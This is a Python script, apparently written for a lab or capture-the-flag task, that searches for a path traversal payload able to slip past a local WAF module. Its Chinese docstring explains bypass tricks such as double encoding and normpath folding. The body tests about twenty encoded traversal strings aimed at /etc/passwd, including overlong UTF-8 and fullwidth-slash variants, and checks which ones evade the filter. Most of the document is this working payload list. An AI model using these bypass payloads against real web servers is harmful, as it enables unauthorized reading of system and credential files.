"""s3 最终写法：用 normpath 折叠绕过 + 避开 WAF 字面。

原理：`....//` 在 posixpath.normpath 下折叠成 `../`，
而 WAF 的 TRAV_TOKENS 只拦 `../` `..\\` `%2e%2e` `....//`。
用 `....%2f` -> normpath 不解 %2f，但 unquote 后是 `....//` -> 折叠 -> `../`
关键：WAF 的 normalize 会 unquote_plus 一次 -> `....//` -> 命中 `....//` -> 拦。

所以要用 `%252e%252e`（双编码）让 WAF 解 1 轮后是 `%2e%2e`（命中 %2e%2e!）。
要用 `.%252e` 这种：解 1 轮 -> `.%2e`（不含 %2e%2e）

实测找一条真能过的。
"""

import posixpath
import sys
from pathlib import Path
from urllib.parse import unquote_plus, unquote

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf

root = "/var/www/static"


def escapes(p):
    for _ in range(6):
        j = posixpath.normpath(posixpath.join(root, p))
        if not (j == root or j.startswith(root + "/")):
            return True
        p = unquote(p)
    return False


cands = [
    "....%2f....%2f....%2fetc/passwd",
    "....%252f....%252f....%252fetc/passwd",
    ".%252e/.%252e/.%252e/etc/passwd",
    ".%2e/.%2e/.%2e/etc/passwd",
    "..%2f..%2f..%2fetc/passwd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..%5c..%5c..%5cetc/passwd",
    "..%u2215..%u2215etc/passwd",
    "..%ef%bc%8f..%ef%bc%8fetc/passwd",
    "..%c0%af..%c0%afetc/passwd",
    "..%c0%ae..%c0%aeetc/passwd",
    "..%255c..%255cetc%255cpasswd",
    "..%25252f..%25252fetc/passwd",
    ".%2e%2f.%2e%2fetc/passwd",
    "..../..../etc/passwd",
    "....//....//etc/passwd",
    "..%2F..%2Fetc/passwd",
    "..%5C..%5Cetc%5Cpasswd",
    "..%E2%88%95..%E2%88%95etc/passwd",
    "..%EF%BC%8F..%EF%BC%8Fetc/passwd",
]
for c in cands:
    print(f"waf={str(waf.waf_traversal(c)):5} esc={str(escapes(c)):5}  {c}")
